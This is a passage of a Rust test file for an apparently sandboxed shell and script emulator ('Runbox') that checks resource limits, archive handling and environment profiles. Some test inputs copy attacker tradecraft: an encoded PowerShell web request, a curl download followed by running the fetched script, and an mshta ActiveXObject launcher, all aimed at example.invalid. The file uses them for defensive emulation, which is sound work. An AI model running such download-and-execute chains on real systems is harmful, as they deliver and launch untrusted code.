use std::collections::BTreeMap;

use base64::Engine as _;
use emulator_core::{
    AnalysisLimits, BinaryFormat, CausalRelation, Engine, EventKind, Host, HostPlatform,
    NetworkResponse, ProcessIntent, ProcessResult,
};
use flate2::{write::GzEncoder, Compression};
use powershell_emulator::PowerShellEmulator;
use std::io::Write;

use crate::{Runbox, RunboxError, RunboxInput, RunboxProfile};

fn make_test_zip(sizes: &[usize]) -> Vec<u8> {
    let mut writer = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    for (index, size) in sizes.iter().copied().enumerate() {
        writer
            .start_file(
                format!("entry{index}.txt"),
                zip::write::FileOptions::default()
                    .compression_method(zip::CompressionMethod::Deflated),
            )
            .unwrap();
        writer.write_all(&vec![b'a'; size]).unwrap();
    }
    writer.finish().unwrap().into_inner()
}

fn zip_test_intent() -> ProcessIntent {
    ProcessIntent {
        program: "tar.exe".into(),
        args: ["-xf", r"C:\Temp\input.zip", "-C", r"C:\out"]
            .into_iter()
            .map(str::to_owned)
            .collect(),
        command_line: "tar -xf".into(),
        origin: "test".into(),
        depth: 1,
        stdin: Vec::new(),
        current_directory: r"C:\Temp".into(),
        causes: Vec::new(),
    }
}

#[test]
fn tar_and_cab_source_reads_enforce_shared_memory_budget() {
    let mut source = Runbox::default();
    source
        .host_mut()
        .add_virtual_file(r"C:\Temp\first", b"aa")
        .unwrap();
    source
        .host_mut()
        .add_virtual_file(r"C:\Temp\second", b"bb")
        .unwrap();
    let mut create = zip_test_intent();
    create.args = ["-cf", r"C:\Temp\staged.tar", "first", "second"]
        .into_iter()
        .map(str::to_owned)
        .collect();
    assert_eq!(
        source.process_request(create).unwrap().unwrap().exit_code,
        0
    );
    let tar = source
        .host()
        .virtual_file(r"C:\Temp\staged.tar")
        .unwrap()
        .to_vec();
    let mut count_limited = Runbox::new(AnalysisLimits {
        max_virtual_files: 1,
        ..AnalysisLimits::default()
    });
    count_limited
        .host_mut()
        .add_virtual_file(r"C:\Temp\input.zip", &tar)
        .unwrap();
    let result = count_limited
        .process_request(zip_test_intent())
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(count_limited.host().virtual_file(r"C:\out\first").is_none());
    let mut cab = b"CFX-CAB\0".to_vec();
    cab.extend_from_slice(&5_u32.to_le_bytes());
    cab.extend_from_slice(b"first");
    cab.extend_from_slice(b"aaaa");
    for (archive, first_content) in [(tar, b"aa".as_slice()), (cab, b"aaaa".as_slice())] {
        let budget = archive.len() * 2 + 4;
        let mut runbox = Runbox::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(budget),
            max_trace_events: 0,
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .add_virtual_file(r"C:\Temp\input.zip", &archive)
            .unwrap();
        let reservation = runbox
            .host()
            .memory_budget()
            .unwrap()
            .reserve(budget - 3)
            .unwrap();
        assert!(matches!(
            runbox.process_request(zip_test_intent()),
            Err(emulator_core::HostError::MemoryLimit)
        ));
        assert!(runbox.host().snapshot().limits_reached > 0);
        assert!(runbox.host().virtual_file(r"C:\out\first").is_none());
        assert_eq!(runbox.host().memory_budget().unwrap().used(), budget - 3);
        drop(reservation);
        let result = runbox.process_request(zip_test_intent()).unwrap().unwrap();
        assert_eq!(result.exit_code, 0);
        assert_eq!(
            runbox.host().virtual_file(r"C:\out\first"),
            Some(first_content)
        );
        assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
    }
}

#[test]
fn archive_utility_input_and_extracted_files_share_memory_budget() {
    let mut cab = b"CFX-CAB\0".to_vec();
    cab.extend_from_slice(&5_u32.to_le_bytes());
    cab.extend_from_slice(b"first");
    cab.extend_from_slice(b"aaaa");
    for (archive, output, size) in [
        (make_test_zip(&[5_000]), r"C:\out\entry0.txt", 5_000),
        (cab, r"C:\out\first", 4),
    ] {
        for scheduled in [false, true] {
            for enough in [false, true] {
                let mut runbox = Runbox::new(AnalysisLimits {
                    max_accounted_memory_bytes: Some(archive.len() + size - usize::from(!enough)),
                    ..AnalysisLimits::default()
                });
                runbox
                    .host_mut()
                    .add_virtual_file(r"C:\Temp\input.zip", &archive)
                    .unwrap();
                let intent = zip_test_intent();
                let result = if scheduled {
                    runbox.process_intent(intent).unwrap();
                    runbox
                        .run_next_process_slice()
                        .unwrap()
                        .unwrap()
                        .result
                        .unwrap()
                } else {
                    runbox.process_request(intent).unwrap().unwrap()
                };
                assert_eq!(result.exit_code == 0, enough);
                if enough {
                    assert_eq!(
                        runbox.host().virtual_file(output),
                        Some(vec![b'a'; size].as_slice())
                    );
                } else {
                    assert!(runbox.host().snapshot().limits_reached > 0);
                    assert!(runbox.host().virtual_file(output).is_none());
                }
                assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
            }
        }
    }
}

#[test]
fn zip_utility_staging_enforces_shared_and_file_budgets() {
    for (mut limits, sizes, held) in [
        (
            AnalysisLimits {
                max_total_virtual_file_bytes: 4096,
                ..AnalysisLimits::default()
            },
            vec![1, 6000],
            0,
        ),
        (
            AnalysisLimits {
                max_virtual_files: 2,
                ..AnalysisLimits::default()
            },
            vec![1, 1, 1],
            0,
        ),
        (
            AnalysisLimits {
                max_accounted_memory_bytes: Some(1000),
                ..AnalysisLimits::default()
            },
            vec![500, 500],
            1,
        ),
    ] {
        limits.max_trace_events = 0;
        for scheduled in [false, true] {
            let archive = make_test_zip(&sizes);
            if held != 0 {
                limits.max_accounted_memory_bytes = Some(1_000 + archive.len());
                assert!(archive.len() * 2 < 1_000 + archive.len() - held);
            }
            let mut runbox = Runbox::new(limits.clone());
            runbox
                .host_mut()
                .add_virtual_file(r"C:\Temp\input.zip", &archive)
                .unwrap();
            let reservation = runbox
                .host()
                .memory_budget()
                .unwrap()
                .reserve(held)
                .unwrap();
            let intent = zip_test_intent();
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .unwrap()
                    .unwrap()
                    .result
                    .unwrap()
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_ne!(result.exit_code, 0);
            assert!(runbox.host().snapshot().limits_reached > 0);
            assert!(runbox.host().virtual_file(r"C:\out\entry0.txt").is_none());
            assert_eq!(runbox.host().memory_budget().unwrap().used(), held);
            drop(reservation);
        }
    }
    let archive = make_test_zip(&[500, 500]);
    let mut runbox = Runbox::new(AnalysisLimits {
        max_accounted_memory_bytes: Some(1_000 + archive.len()),
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file(r"C:\Temp\input.zip", &archive)
        .unwrap();
    let result = runbox.process_request(zip_test_intent()).unwrap().unwrap();
    assert_eq!(result.exit_code, 0);
    assert_eq!(
        runbox.host().virtual_file(r"C:\out\entry0.txt"),
        Some(vec![b'a'; 500].as_slice())
    );
    assert_eq!(
        runbox.host().virtual_file(r"C:\out\entry1.txt"),
        Some(vec![b'a'; 500].as_slice())
    );
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
}

#[test]
fn powershell_zip_staging_uses_runbox_shared_memory_budget() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_accounted_memory_bytes: Some(4096),
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file(r"C:\Temp\file.txt", &vec![b'a'; 2000])
        .unwrap();
    runbox
        .emulate(RunboxInput::PowerShellScript(
            r"Compress-Archive -Path 'C:\Temp\file.txt' -DestinationPath 'C:\Temp\archive.zip'"
                .into(),
        ))
        .unwrap();
    assert!(
        runbox
            .host()
            .virtual_file(r"C:\Temp\archive.zip")
            .unwrap()
            .len()
            * 2
            < 4096 - 2100
    );
    let reservation = runbox
        .host()
        .memory_budget()
        .unwrap()
        .reserve(2100)
        .unwrap();
    let extraction = r"Expand-Archive -Path 'C:\Temp\archive.zip' -DestinationPath 'C:\out'";
    runbox
        .emulate(RunboxInput::PowerShellScript(extraction.into()))
        .unwrap();
    assert!(runbox.host().virtual_file(r"C:\out\file.txt").is_none());
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 2100);
    drop(reservation);
    runbox
        .emulate(RunboxInput::PowerShellScript(extraction.into()))
        .unwrap();
    assert_eq!(
        runbox.host().virtual_file(r"C:\out\file.txt"),
        Some(vec![b'a'; 2000].as_slice())
    );
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
}

#[test]
fn profiles_select_platform_and_deserialize_limit_overrides() {
    let profile: RunboxProfile = serde_json::from_str(
        r#"{"platform":"linux","limits":{"max_steps":12,"max_virtual_volume_bytes":4096,"max_accounted_memory_bytes":8192}}"#,
    )
    .unwrap();
    let runbox = Runbox::from_profile(profile);
    assert_eq!(runbox.host().platform(), emulator_core::HostPlatform::Linux);
    assert_eq!(runbox.host().limits().max_steps, 12);
    assert_eq!(
        runbox.host().limits().max_accounted_memory_bytes,
        Some(8192)
    );
    assert_eq!(runbox.host().virtual_volume().capacity_bytes, 4096);
    assert_eq!(
        runbox.host().limits().max_depth,
        AnalysisLimits::default().max_depth
    );
    assert_eq!(
        Runbox::from_profile(RunboxProfile::macos())
            .host()
            .platform(),
        emulator_core::HostPlatform::MacOs
    );
    assert_eq!(
        Runbox::from_profile(RunboxProfile::windows())
            .host()
            .platform(),
        emulator_core::HostPlatform::Windows
    );
}

#[test]
fn host_clock_is_opt_in_and_flagged_in_snapshots() {
    let default = Runbox::from_profile(RunboxProfile::default());
    assert_eq!(
        serde_json::to_value(default.host().snapshot()).unwrap()["clock_source"],
        "deterministic"
    );
    assert_eq!(default.virtual_time().iso8601, "2024-01-01T00:00:00Z");

    let profile: RunboxProfile = serde_json::from_str(r#"{"clock":"host"}"#).unwrap();
    let mut runbox = Runbox::from_profile(profile);
    let snapshot = serde_json::to_value(runbox.host().snapshot()).unwrap();
    assert_eq!(snapshot["clock_source"], "host");

    let before = chrono::Utc::now().timestamp() - 1;
    let powershell = PowerShellEmulator::new()
        .emulate("Get-Date", &mut runbox, 0)
        .unwrap()
        .last_value
        .unwrap()
        .as_string();
    let cmd = cmd_emulator::CmdEmulator::new()
        .emulate("echo %DATE% %TIME%", &mut runbox, 0)
        .unwrap()
        .stdout
        .join("");
    let after = chrono::Utc::now().timestamp() + 1;
    let powershell_time = chrono::DateTime::parse_from_rfc3339(&powershell)
        .unwrap()
        .timestamp();
    let cmd_time = chrono::NaiveDateTime::parse_from_str(&cmd, "%a %m/%d/%Y %H:%M:%S%.f")
        .unwrap()
        .and_utc()
        .timestamp();
    assert!((before..=after).contains(&powershell_time));
    assert!((before..=after).contains(&cmd_time));
}

#[test]
fn bash_directory_reads_update_timestamps_through_runbox_host() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_directory("/tmp/clock-dir")
        .unwrap();
    let original = emulator_core::VirtualTimestamps {
        created_millis: 10,
        modified_millis: 20,
        accessed_millis: 30,
    };
    runbox
        .host_mut()
        .set_virtual_directory_timestamps("/tmp/clock-dir", original)
        .unwrap();
    bash_emulator::BashEmulator::new()
        .emulate("ls /tmp/clock-dir", &mut runbox, 0)
        .unwrap();
    assert_eq!(
        runbox.host().virtual_directory_timestamps("/tmp/clock-dir"),
        Some(emulator_core::VirtualTimestamps {
            accessed_millis: runbox.virtual_time().unix_millis,
            ..original
        })
    );
}

#[test]
fn host_path_search_reports_non_directory_components() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/parent", b"")
        .unwrap();
    assert!(matches!(
        runbox.check_path_search("/tmp/parent/child"),
        Err(emulator_core::HostError::NotDirectory)
    ));
    runbox
        .host_mut()
        .add_virtual_directory("/tmp/locked")
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_directory_mode("/tmp/locked", 0o600)
        .unwrap();
    assert!(matches!(
        runbox.check_path_search("/tmp/locked/child"),
        Err(emulator_core::HostError::AccessDenied)
    ));
    assert!(runbox.check_path_search("/tmp/missing").is_ok());
}

#[test]
fn host_deletion_reports_non_directory_components() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/parent", b"parent")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file("/tmp/file", b"file")
        .unwrap();
    runbox.host_mut().add_virtual_directory("/tmp/dir").unwrap();
    assert!(matches!(
        runbox.try_delete_file("/tmp/parent/../file", Engine::Runbox, 0),
        Err(emulator_core::HostError::NotDirectory)
    ));
    assert!(matches!(
        runbox.try_delete_directory("/tmp/parent/../dir", true, Engine::Runbox, 0),
        Err(emulator_core::HostError::NotDirectory)
    ));
    assert_eq!(runbox.host().virtual_file("/tmp/file"), Some(&b"file"[..]));
    assert!(runbox.host().directory_exists("/tmp/dir"));
}

#[test]
fn host_directory_access_reports_non_directory_components() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/parent", b"parent")
        .unwrap();
    assert!(matches!(
        runbox.check_directory_access("/tmp/parent/child", true, true),
        Err(emulator_core::HostError::NotDirectory)
    ));
    assert!(matches!(
        runbox.access_directory_for_read("/tmp/parent/child", true),
        Err(emulator_core::HostError::NotDirectory)
    ));
}

#[test]
fn host_read_errors_are_forwarded_to_interpreters() {
    let mut runbox = Runbox::from_profile(RunboxProfile::linux());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/read-protected", b"secret")
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_file_mode("/tmp/read-protected", 0o200)
        .unwrap();
    assert!(matches!(
        runbox.try_read_file("/tmp/read-protected", Engine::Bash, 0),
        Err(emulator_core::HostError::AccessDenied)
    ));
}

#[test]
fn host_randomness_is_opt_in_and_flagged_in_snapshots() {
    fn samples(profile: RunboxProfile) -> (String, String, String, Vec<String>) {
        let mut runbox = Runbox::from_profile(profile);
        let cmd = cmd_emulator::CmdEmulator::new()
            .emulate(
                "echo %RANDOM% %RANDOM% %RANDOM% %RANDOM% %RANDOM%",
                &mut runbox,
                0,
            )
            .unwrap()
            .stdout
            .join("");
        let mut powershell = PowerShellEmulator::new();
        let random = format!(
            "{:?}",
            powershell
                .emulate("Get-Random -Count 4", &mut runbox, 0)
                .unwrap()
                .last_value
        );
        let filename = powershell
            .emulate("[System.IO.Path]::GetRandomFileName()", &mut runbox, 0)
            .unwrap()
            .last_value
            .unwrap()
            .as_string();
        powershell
            .emulate("$r = New-Object Random", &mut runbox, 0)
            .unwrap();
        let mut next = Vec::new();
        for _ in 0..3 {
            next.push(
                powershell
                    .emulate("$r.Next(0, 1000000000)", &mut runbox, 0)
                    .unwrap()
                    .last_value
                    .unwrap()
                    .as_string(),
            );
        }
        (cmd, random, filename, next)
    }

    let deterministic = Runbox::from_profile(RunboxProfile::default());
    assert_eq!(
        serde_json::to_value(deterministic.host().snapshot()).unwrap()["random_source"],
        "deterministic"
    );
    assert_eq!(deterministic.host_random_u64().unwrap(), None);

    let profile: RunboxProfile = serde_json::from_str(r#"{"randomness":"host"}"#).unwrap();
    let runbox = Runbox::from_profile(profile.clone());
    let snapshot = serde_json::to_value(runbox.host().snapshot()).unwrap();
    assert_eq!(snapshot["random_source"], "host");
    assert!(runbox.host_random_u64().unwrap().is_some());

    let baseline = samples(RunboxProfile::default());
    assert_eq!(baseline, samples(RunboxProfile::default()));
    let host = samples(profile);
    assert_ne!(host.0, baseline.0);
    assert_ne!(host.1, baseline.1);
    assert_ne!(host.2, baseline.2);
    assert_ne!(host.3, baseline.3);
}

#[test]
fn profiles_apply_platform_sensitive_environment_overrides() {
    let profile: RunboxProfile = serde_json::from_str(
        r#"{"platform":"windows","environment":{"USERNAME":"custom","ComSpec":null,"CUSTOM":"value"}}"#,
    )
    .unwrap();
    let runbox = Runbox::from_profile(profile);
    assert_eq!(runbox.host().environment("username"), Some("custom"));
    assert_eq!(runbox.host().environment("COMSPEC"), None);
    assert_eq!(runbox.host().environment("custom"), Some("value"));

    let profile: RunboxProfile = serde_json::from_str(
        r#"{"platform":"linux","environment":{"USER":"other","user":"lower","HOME":null}}"#,
    )
    .unwrap();
    let runbox = Runbox::from_profile(profile);
    assert_eq!(runbox.host().environment("USER"), Some("other"));
    assert_eq!(runbox.host().environment("user"), Some("lower"));
    assert_eq!(runbox.host().environment("HOME"), None);
    assert_eq!(runbox.host().environment("SHELL"), Some("/bin/bash"));

    let profile: RunboxProfile = serde_json::from_str(
        r#"{"platform":"mac_os","environment":{"USER":"mac-user","HOME":null}}"#,
    )
    .unwrap();
    let runbox = Runbox::from_profile(profile);
    assert_eq!(runbox.host().environment("USER"), Some("mac-user"));
    assert_eq!(runbox.host().environment("HOME"), None);
    assert_eq!(runbox.host().environment("SHELL"), Some("/bin/zsh"));
}

#[test]
fn configured_input_limit_applies_to_runbox_and_individual_interpreters() {
    let limits = AnalysisLimits {
        max_input_bytes: 4,
        ..AnalysisLimits::default()
    };
    for input in [
        RunboxInput::RawCommand("echo x".into()),
        RunboxInput::PowerShellScript("echo x".into()),
        RunboxInput::BashScript("echo x".into()),
        RunboxInput::LinuxShellScript("echo x".into()),
    ] {
        assert!(Runbox::new(limits.clone()).emulate(input).is_err());
    }
    let mut host = emulator_core::VirtualHost::new(limits.clone());
    assert!(cmd_emulator::CmdEmulator::new()
        .emulate("echo x", &mut host, 0)
        .is_err());
    assert!(cmd_emulator::CmdEmulator::new()
        .emulate_batch("echo x", &mut host, 0)
        .is_err());
    assert!(powershell_emulator::PowerShellEmulator::new()
        .emulate("echo x", &mut host, 0)
        .is_err());
    assert!(windows_script_emulator::WindowsScriptEmulator::new()
        .emulate(
            "hello",
            windows_script_emulator::ScriptLanguage::JScript,
            windows_script_emulator::ScriptHost::WScript,
            &[] as &[String],
            &mut host,
            0
        )
        .is_err());
    let mut linux = emulator_core::VirtualHost::linux(limits);
    assert!(bash_emulator::BashEmulator::new()
        .emulate("echo x", &mut linux, 0)
        .is_err());
    assert!(bash_emulator::BashEmulator::new()
        .emulate("echo", &mut linux, 0)
        .is_ok());
    assert!(bash_emulator::BashEmulator::new()
        .emulate("#éé", &mut linux, 0)
        .is_err());
}

#[test]
fn input_limit_can_be_raised_above_the_previous_hard_cap() {
    let source = format!("#{}", "x".repeat(1024 * 1024));
    let mut host = emulator_core::VirtualHost::linux(AnalysisLimits {
        max_input_bytes: source.len(),
        ..AnalysisLimits::default()
    });
    assert!(bash_emulator::BashEmulator::new()
        .emulate(&source, &mut host, 0)
        .is_ok());
}

#[test]
fn oversized_child_input_propagates_as_an_analysis_limit() {
    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_input_bytes: 4,
        ..AnalysisLimits::default()
    });
    let intent = ProcessIntent {
        program: "bash".into(),
        args: vec!["-c".into(), "echo x".into()],
        command_line: "bash -c 'echo x'".into(),
        origin: "test".into(),
        depth: 1,
        stdin: Vec::new(),
        current_directory: "/tmp".into(),
        causes: Vec::new(),
    };
    assert!(matches!(
        runbox.process_request(intent),
        Err(emulator_core::HostError::InputLimit { limit: 4 })
    ));
    assert!(runbox.host().snapshot().limits_reached > 0);
}

#[test]
fn execution_budget_resets_between_submissions_and_counts_nested_work() {
    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_steps: 20,
        max_execution_steps: Some(2),
        ..AnalysisLimits::default()
    });
    for _ in 0..2 {
        assert!(runbox
            .emulate(RunboxInput::LinuxShellScript("echo x".into()))
            .is_ok());
    }
    assert!(matches!(
        runbox.emulate(RunboxInput::LinuxShellScript("echo x; echo y".into())),
        Err(crate::RunboxError::Bash(bash_emulator::BashError::Host(
            emulator_core::HostError::ExecutionStepLimit
        )))
    ));
    assert!(runbox
        .emulate(RunboxInput::LinuxShellScript("echo x".into()))
        .is_ok());
}

#[test]
fn nested_child_shares_the_execution_budget_and_limit_propagates() {
    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_execution_steps: Some(3),
        ..AnalysisLimits::default()
    });
    let result = runbox.emulate(RunboxInput::LinuxShellScript("bash -c 'echo x'".into()));
    assert!(matches!(
        result,
        Err(crate::RunboxError::Bash(bash_emulator::BashError::Host(
            emulator_core::HostError::ExecutionStepLimit
        )))
    ));
    assert!(runbox.host().snapshot().limits_reached > 0);
    assert!(runbox
        .emulate(RunboxInput::LinuxShellScript("echo x".into()))
        .is_ok());
}

#[test]
fn standalone_interpreters_apply_execution_limits() {
    let limits = AnalysisLimits {
        max_execution_steps: Some(0),
        ..AnalysisLimits::default()
    };
    let mut host = emulator_core::VirtualHost::new(limits.clone());
    assert!(matches!(
        cmd_emulator::CmdEmulator::new().emulate("echo x", &mut host, 0),
        Err(cmd_emulator::CmdError::Host(
            emulator_core::HostError::ExecutionStepLimit
        ))
    ));
    assert!(matches!(
        powershell_emulator::PowerShellEmulator::new().emulate("echo x", &mut host, 0),
        Err(powershell_emulator::PowerShellError::Host(
            emulator_core::HostError::ExecutionStepLimit
        ))
    ));
    assert!(matches!(
        windows_script_emulator::WindowsScriptEmulator::new().emulate(
            "1",
            windows_script_emulator::ScriptLanguage::JScript,
            windows_script_emulator::ScriptHost::WScript,
            &[] as &[String],
            &mut host,
            0
        ),
        Err(windows_script_emulator::ScriptError::Host(
            emulator_core::HostError::ExecutionStepLimit
        ))
    ));
    let mut linux = emulator_core::VirtualHost::linux(limits);
    assert!(matches!(
        bash_emulator::BashEmulator::new().emulate("echo x", &mut linux, 0),
        Err(bash_emulator::BashError::Host(
            emulator_core::HostError::ExecutionStepLimit
        ))
    ));
}

fn minimal_elf64() -> Vec<u8> {
    let mut bytes = vec![0_u8; 120];
    bytes[0..4].copy_from_slice(b"\x7fELF");
    bytes[4] = 2;
    bytes[5] = 1;
    bytes[6] = 1;
    bytes[16..18].copy_from_slice(&2_u16.to_le_bytes());
    bytes[18..20].copy_from_slice(&62_u16.to_le_bytes());
    bytes[20..24].copy_from_slice(&1_u32.to_le_bytes());
    bytes[24..32].copy_from_slice(&0x0040_0078_u64.to_le_bytes());
    bytes[32..40].copy_from_slice(&64_u64.to_le_bytes());
    bytes[52..54].copy_from_slice(&64_u16.to_le_bytes());
    bytes[54..56].copy_from_slice(&56_u16.to_le_bytes());
    bytes[56..58].copy_from_slice(&1_u16.to_le_bytes());
    bytes[58..60].copy_from_slice(&64_u16.to_le_bytes());
    bytes[64..68].copy_from_slice(&1_u32.to_le_bytes());
    bytes[68..72].copy_from_slice(&5_u32.to_le_bytes());
    bytes[80..88].copy_from_slice(&0x0040_0000_u64.to_le_bytes());
    bytes[88..96].copy_from_slice(&0x0040_0000_u64.to_le_bytes());
    bytes[96..104].copy_from_slice(&120_u64.to_le_bytes());
    bytes[104..112].copy_from_slice(&120_u64.to_le_bytes());
    bytes[112..120].copy_from_slice(&0x1000_u64.to_le_bytes());
    bytes
}

#[test]
fn dispatches_encoded_powershell_without_host_execution() {
    let script = "Invoke-WebRequest 'https://example.invalid/payload'";
    let utf16 = script
        .encode_utf16()
        .flat_map(u16::to_le_bytes)
        .collect::<Vec<_>>();
    let encoded = base64::engine::general_purpose::STANDARD.encode(utf16);
    let mut runbox = Runbox::default();

    let result = runbox
        .emulate(RunboxInput::RawCommand(format!(
            "powershell.exe -NoProfile -EncodedCommand {encoded}"
        )))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::NetworkIntent));
    assert!(result
        .snapshot
        .artifacts
        .iter()
        .any(|artifact| artifact.name == "encoded-command.ps1"));
}

#[test]
fn attempted_native_execution_is_inspected_but_never_run() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .write_file("/tmp/curl", &minimal_elf64(), false, Engine::Runbox, 0)
        .unwrap();
    runbox
        .host_mut()
        .register_executable("/tmp/curl", Engine::Runbox, 0)
        .unwrap();

    let result = runbox
        .emulate(RunboxInput::LinuxShellScript("/tmp/curl".into()))
        .unwrap();

    assert_eq!(result.snapshot.binary_inspections.len(), 1);
    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Unsupported
            && event
                .message
                .contains("native binary execution intentionally not performed")
    }));
}

#[test]
fn powershell_process_launch_surfaces_return_synchronous_output() {
    let mut runbox = Runbox::default();
    let mut emulator = PowerShellEmulator::new();

    emulator
        .emulate(
            r"
& 'cmd.exe' '/c' 'echo invocation-output'
$started = Start-Process -FilePath 'cmd.exe' -ArgumentList '/c echo start-output'
Write-Output $started.StandardOutput
$dotnet = [Diagnostics.Process]::Start('cmd.exe', '/c echo dotnet-output')
Write-Output $dotnet.StandardOutput
",
            &mut runbox,
            0,
        )
        .unwrap();

    assert_eq!(
        emulator.drain_stdout(),
        ["invocation-output", "start-output", "dotnet-output"]
    );
}

#[test]
fn powershell_parent_retains_native_cmd_stderr() {
    let mut runbox = Runbox::default();
    let mut emulator = PowerShellEmulator::new();

    emulator
        .emulate(r"cmd.exe /c type C:\missing.txt", &mut runbox, 0)
        .unwrap();

    assert!(emulator
        .drain_stderr()
        .iter()
        .any(|line| line.contains("cannot find the file")));
}

#[test]
fn powershell_stream_reader_preserves_cursor_after_memory_exhaustion() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_accounted_memory_bytes: Some(5),
        ..AnalysisLimits::default()
    });
    let mut emulator = PowerShellEmulator::new();
    let stream = emulator
        .emulate(
            "$s = [IO.MemoryStream]::new([byte[]](255, 65)); $r = [IO.StreamReader]::new($s); $s",
            &mut runbox,
            0,
        )
        .unwrap()
        .last_value
        .unwrap();
    let result = emulator.emulate("$r.ReadToEnd()", &mut runbox, 0);
    assert!(matches!(
        result,
        Err(powershell_emulator::PowerShellError::Host(
            emulator_core::HostError::MemoryLimit
        ))
    ));
    let serialized = serde_json::to_value(stream).unwrap();
    assert_eq!(serialized["value"]["Position"]["value"], 0);
}

#[test]
fn cmd_writes_to_virtual_files_and_dispatches_children() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "echo harmless>C:\Temp\a.txt & powershell -Command Write-Output safe""#
                .into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .virtual_files
        .iter()
        .any(|file| file.path.ends_with(r"\temp\a.txt")));
    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Output
            && event.data.get("value").is_some_and(|value| value == "safe")
    }));
}

#[test]
fn models_mshta_javascript_shell_run() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"mshta.exe "javascript:new ActiveXObject('WScript.Shell').Run('powershell -Command Write-Output safe');close()""#
                .into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::ProcessIntent));
}

#[test]
fn downloader_utilities_consume_synthetic_responses() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/tool.bin",
        NetworkResponse::text("fixture"),
    );

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            "curl.exe -o C:\\Temp\\tool.bin https://example.invalid/tool.bin".into(),
        ))
        .unwrap();

    assert!(result.snapshot.virtual_files.iter().any(|file| {
        file.path.ends_with(r"\temp\tool.bin") && file.text.as_deref() == Some("fixture")
    }));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::NetworkIntent));
}

#[test]
fn cmd_delayed_expansion_and_redirection_use_the_shared_host() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /v:on /c "set NAME=safe & echo !NAME!>C:\Temp\name.txt""#.into(),
        ))
        .unwrap();

    assert!(result.snapshot.virtual_files.iter().any(|file| {
        file.path.ends_with(r"\temp\name.txt") && file.text.as_deref() == Some("safe\r\n")
    }));
}

#[test]
fn cmd_download_then_powershell_file_executes_in_order() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/stage.ps1",
        NetworkResponse::text("Write-Output 'downloaded stage'"),
    );

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "curl.exe -o C:\Temp\stage.ps1 https://example.invalid/stage.ps1 && powershell.exe -File C:\Temp\stage.ps1""#
                .into(),
        ))
        .unwrap();

    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Output
            && event
                .data
                .get("value")
                .is_some_and(|value| value == "downloaded stage")
    }));
    assert!(result.snapshot.virtual_files.iter().any(|file| {
        file.path.ends_with(r"\temp\stage.ps1")
            && file
                .text
                .as_deref()
                .is_some_and(|text| text.contains("Write-Output"))
    }));
}

#[test]
fn batch_file_association_preserves_arguments_and_subroutines() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .write_file(
            r"C:\Temp\stage.cmd",
            b"@echo off\r\ncall :show %1\r\ngoto :eof\r\n:show\r\necho argument=%1\r\nexit /b 0\r\n",
            false,
            Engine::Runbox,
            0,
        )
        .unwrap();

    let result = runbox
        .emulate(RunboxInput::RawCommand(r"C:\Temp\stage.cmd safe".into()))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message == "argument=safe" }));
}

#[test]
fn cmd_pipeline_filters_virtual_file_content() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "(echo alpha&echo beta-123&echo gamma-456)>C:\Temp\data.txt && type C:\Temp\data.txt | findstr [0-9]""#
                .into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message.contains("beta-123") }));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message.contains("gamma-456") }));
}

#[test]
fn cmd_for_f_consumes_synchronous_powershell_output() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
